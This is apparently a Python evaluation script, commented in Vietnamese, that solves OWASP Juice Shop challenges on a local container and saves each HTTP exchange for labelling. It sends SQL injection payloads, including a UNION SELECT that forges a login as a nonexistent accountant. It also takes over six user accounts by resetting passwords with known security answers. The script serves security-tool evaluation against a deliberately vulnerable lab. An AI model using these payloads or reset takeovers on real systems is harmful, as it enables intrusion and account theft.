"""Vòng ba trên OWASP Juice Shop: giải các thử thách CHƯA dùng ở vòng một và vòng hai,
chụp từng transaction thành cặp tệp .req.txt / .res.txt.

Làm theo đúng cách của vòng hai (plan/tai-evaluation/20261130-vong2/solve_and_capture.py):
đích là container `juice-shop` khởi động lại về trạng thái sạch (`docker restart juice-shop`),
sổ `/api/Challenges/` được chụp trước và sau làm bằng chứng thử thách nào đã chuyển sang
solved. Tệp này chỉ giải và chụp; nhãn gán ở cases/E_vong3_ca.csv, phép đo ở e_vong3_do.py.

    .venv/bin/python docs/do-luong/2026-12-07/scripts/e_vong3_giai.py

Thử thách dùng ở vòng này (chưa xuất hiện ở hai vòng trước):
  SQL Injection   christmasSpecialChallenge, ephemeralAccountantChallenge
  Password Reset  resetPasswordBjoernOwaspChallenge, resetPasswordBjoernChallenge,
                  resetPasswordMortyChallenge, resetPasswordUvoginChallenge,
                  geoStalkingMetaChallenge, geoStalkingVisualChallenge
Câu trả lời bảo mật lấy từ dữ liệu tĩnh của chính ứng dụng thử nghiệm
(data/static/users.yml, config/default.yml), thay cho bước tra cứu OSINT.
"""

import json
import time
from pathlib import Path
from urllib.parse import urlsplit

import requests

ROOT = Path(__file__).resolve().parents[1]
OUT = ROOT / "raw" / "E_vong3"
CAPTURES = OUT / "captures"
BASE = "http://127.0.0.1:3000"
JSON_HEADERS = {"Content-Type": "application/json", "Accept": "application/json"}
REASONS = {200: "OK", 201: "Created", 400: "Bad Request", 401: "Unauthorized",
           403: "Forbidden", 404: "Not Found", 500: "Internal Server Error"}


class Lab:
    """Phiên requests ghi mỗi lời gọi có tên thành một cặp bản tin HTTP thô (như labkit.Lab)."""

    def __init__(self, prefix: str):
        self.prefix = prefix
        self.s = requests.Session()
        self.s.headers.update({"User-Agent": "Mozilla/5.0 (X11; Linux x86_64)",
                               "Accept-Encoding": "identity", "Accept": "application/json"})

    def __call__(self, method: str, path: str, name: str | None = None, **kw):
        kw.setdefault("timeout", 30)
        kw.setdefault("allow_redirects", False)
        response = self.s.request(method, BASE + path, **kw)
        if name:
            self.save(f"{self.prefix}-{name}", response)
        print(f"  {method} {path[:70]} -> {response.status_code} ({len(response.content)}B)"
              + (f" [{name}]" if name else ""), flush=True)
        return response

    def get(self, path, name=None, **kw):
        return self("GET", path, name, **kw)

    def post(self, path, name=None, **kw):
        return self("POST", path, name, **kw)

    @staticmethod
    def save(name: str, response) -> None:
        request = response.request
        parts = urlsplit(request.url)
        target = (parts.path or "/") + (f"?{parts.query}" if parts.query else "")
        lines = [f"{request.method} {target} HTTP/1.1", f"Host: {parts.netloc}"]
        lines += [f"{k}: {v}" for k, v in request.headers.items() if k.lower() != "host"]
        body = request.body or ""
        if isinstance(body, bytes):
            body = body.decode("utf-8", "replace")
        (CAPTURES / f"{name}.req.txt").write_text("\n".join(lines) + "\n\n" + body, "utf-8")
        head = [f"HTTP/1.1 {response.status_code} {REASONS.get(response.status_code, '')}".strip()]
        head += [f"{k}: {v}" for k, v in response.raw.headers.items()
                 if k.lower() not in {"content-encoding", "transfer-encoding", "content-length"}]
        (CAPTURES / f"{name}.res.txt").write_text("\n".join(head) + "\n\n" + response.text,
                                                  "utf-8")


def ledger(name: str) -> list[str]:
    data = requests.get(f"{BASE}/api/Challenges/", timeout=30).json()["data"]
    (OUT / f"challenges-{name}.json").write_text(json.dumps(data, indent=1), "utf-8")
    solved = sorted(c["key"] for c in data if c.get("solved"))
    print(f"[sổ {name}] solved {len(solved)}/{len(data)}", flush=True)
    return solved


def main() -> None:
    CAPTURES.mkdir(parents=True, exist_ok=False)  # không ghi đè một lượt đã chụp
    before = ledger("before")
    if before:
        raise SystemExit(f"đích chưa sạch, đã có {len(before)} thử thách solved: dừng")

    # ── sql_injection: christmasSpecialChallenge ──
    sqli = Lab("r3-sqli")
    sqli.get("/rest/products/search?q=christmas", "benign-search-christmas")
    sqli.get("/rest/products/search", "vuln-search-quote", params={"q": "christmas'"})
    listing = sqli.get("/rest/products/search", "vuln-search-comment-out-deleted",
                       params={"q": "'))--"})
    products = listing.json().get("data", []) if listing.status_code == 200 else []
    special = next((p for p in products if "Christmas" in str(p.get("name"))), None)
    print(f"  sản phẩm Giáng sinh: {special and (special['id'], special['name'])}", flush=True)
    shopper = Lab("r3-sqli")
    shopper.post("/api/Users", json={"email": "r3-khach@test.local", "password": "R3-Pwd-12345!",
                                     "passwordRepeat": "R3-Pwd-12345!",
                                     "securityQuestion": {"id": 1}, "securityAnswer": "x"},
                 headers=JSON_HEADERS)
    auth = shopper.post("/rest/user/login", json={"email": "r3-khach@test.local",
                                                  "password": "R3-Pwd-12345!"},
                        headers=JSON_HEADERS).json()["authentication"]
    shopper.s.headers["Authorization"] = f"Bearer {auth['token']}"
    if special:
        shopper.post("/api/BasketItems", json={"ProductId": special["id"],
                                               "BasketId": str(auth["bid"]), "quantity": 1},
                     headers=JSON_HEADERS)
        shopper.post(f"/rest/basket/{auth['bid']}/checkout", json={}, headers=JSON_HEADERS)

    # ── sql_injection: ephemeralAccountantChallenge ──
    login = Lab("r3-sqli")
    ghost = "acc0unt4nt@juice-sh.op"
    login.post("/rest/user/login", "benign-login-unknown-accountant",
               json={"email": ghost, "password": "khong-co-tai-khoan"}, headers=JSON_HEADERS)
    login.post("/rest/user/login", "vuln-login-quote",
               json={"email": ghost + "'", "password": "x"}, headers=JSON_HEADERS)
    login.post("/rest/user/login", "vuln-login-union-column-count",
               json={"email": "' UNION SELECT 1,2,3--", "password": "x"}, headers=JSON_HEADERS)
    columns = ("15 as 'id', '' as 'username', 'acc0unt4nt@juice-sh.op' as 'email', "
               "'12345' as 'password', 'accounting' as 'role', '123' as 'deluxeToken', "
               "'1.2.3.4' as 'lastLoginIp', '/assets/public/images/uploads/default.svg' as "
               "'profileImage', '' as 'totpSecret', 1 as 'isActive', "
               "'1999-08-16 14:14:41.644 +00:00' as 'createdAt', "
               "'1999-08-16 14:14:41.644 +00:00' as 'updatedAt', null as 'deletedAt'")
    login.post("/rest/user/login", "vuln-login-union-ephemeral-user",
               json={"email": f"' UNION SELECT * FROM (SELECT {columns})--", "password": "x"},
               headers=JSON_HEADERS)

    # ── password_reset: sáu thử thách dùng luồng Forgot Password ──
    accounts = [
        ("bjoern-owasp", "bjoern@owasp.org", "Zaya"),
        ("bjoern", "bjoern@juice-sh.op", "West-2082"),
        ("morty", "morty@juice-sh.op", "5N0wb41L"),
        ("uvogin", "uvogin@juice-sh.op", "Silence of the Lambs"),
        ("john", "john@juice-sh.op", "Daniel Boone National Forest"),
        ("emma", "emma@juice-sh.op", "ITsec"),
    ]
    for who, email, answer in accounts:
        reset = Lab("r3-reset")
        new = f"R3-Moi-{who}-2026!"
        reset.get("/rest/user/security-question", f"benign-question-{who}",
                  params={"email": email})
        reset.post("/rest/user/reset-password", f"benign-wrong-answer-{who}",
                   json={"email": email, "answer": "cau-tra-loi-sai", "new": new, "repeat": new},
                   headers=JSON_HEADERS)
        reset.post("/rest/user/reset-password", f"vuln-reset-{who}",
                   json={"email": email, "answer": answer, "new": new, "repeat": new},
                   headers=JSON_HEADERS)

    time.sleep(3)
    after = ledger("after")
    delta = sorted(set(after) - set(before))
    (OUT / "solved-delta.json").write_text(json.dumps(delta, indent=1), "utf-8")
    print(f"thử thách chuyển sang solved trong lượt này: {len(delta)}")
    for key in delta:
        print("  ", key)


if __name__ == "__main__":
    main()
